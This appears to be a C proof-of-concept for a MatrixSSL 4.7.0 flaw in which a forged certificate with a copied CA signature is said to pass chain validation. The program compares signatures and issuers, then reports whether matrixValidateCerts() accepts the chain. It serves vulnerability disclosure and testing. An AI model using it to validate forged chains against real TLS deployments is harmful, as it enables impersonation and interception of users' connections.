/* poc.c -- MatrixSSL 4.7.0-open: a forged certificate whose signatureValue is a byte
 * copy of a trusted CA certificate's signatureValue passes certificate validation,
 * although its issuer matches no trusted certificate and no private key of the CA
 * was needed to produce it.
 *
 * Uses the same public entry point as the TLS stack and as MatrixSSL's own
 * matrixssl/test/certValidate tool: matrixValidateCerts().
 *
 * usage: poc <ca.pem> <chain.pem> [expectedName]
 */
#include <stdio.h>
#include <string.h>
#include "matrixssl/matrixsslApi.h"

static void describe(const char *label, psX509Cert_t *c)
{
    int i;
    printf("  %-7s subject=\"%s\" issuer=\"%s\" signatureValue(%u bytes) =",
           label, c->subject.commonName, c->issuer.commonName, (unsigned)c->signatureLen);
    for (i = 0; i < 16 && (unsigned)i < c->signatureLen; i++) {
        printf("%s%02x", i ? " " : " ", c->signature[i]);
    }
    printf("...\n");
}

int main(int argc, char **argv)
{
    psX509Cert_t *trusted = NULL, *chain = NULL, *found = NULL, *c;
    int32 rc;
    int i, same;

    if (argc < 3) {
        fprintf(stderr, "usage: %s <ca.pem> <chain.pem> [expectedName]\n", argv[0]);
        return 2;
    }
    if (matrixSslOpen() < 0) {
        fprintf(stderr, "matrixSslOpen failed\n");
        return 2;
    }
    if (psX509ParseCertFile(NULL, argv[1], &trusted, 0) <= 0 ||
        psX509ParseCertFile(NULL, argv[2], &chain, 0) <= 0) {
        fprintf(stderr, "parse failure\n");
        return 2;
    }
    printf("trusted:\n");
    describe("[0]", trusted);
    printf("chain:\n");
    for (i = 0, c = chain; c != NULL; c = c->next, i++) {
        char label[16];
        snprintf(label, sizeof(label), "[%d]", i);
        describe(label, c);
        same = c->signatureLen == trusted->signatureLen &&
               c->signatureLen > 0 &&
               memcmp(c->signature, trusted->signature, c->signatureLen) == 0;
        printf("          signatureValue identical to trusted[0]: %s; issuer == trusted[0] subject: %s\n",
               same ? "YES" : "no",
               strcmp(c->issuer.commonName, trusted->subject.commonName) == 0 ? "YES" : "no");
    }

    rc = matrixValidateCerts(NULL, chain, trusted, argc > 3 ? argv[3] : NULL, &found, NULL, NULL);
    printf("matrixValidateCerts() -> %d  (%s)\n", (int)rc,
           rc >= 0 ? "chain ACCEPTED" : "chain rejected");
    for (i = 0, c = chain; c != NULL; c = c->next, i++) {
        printf("  chain[%d] authStatus=%d (1 = PASS)\n", i, (int)c->authStatus);
    }
    psX509FreeCert(trusted);
    psX509FreeCert(chain);
    matrixSslClose();
    return rc >= 0 ? 0 : 1;
}
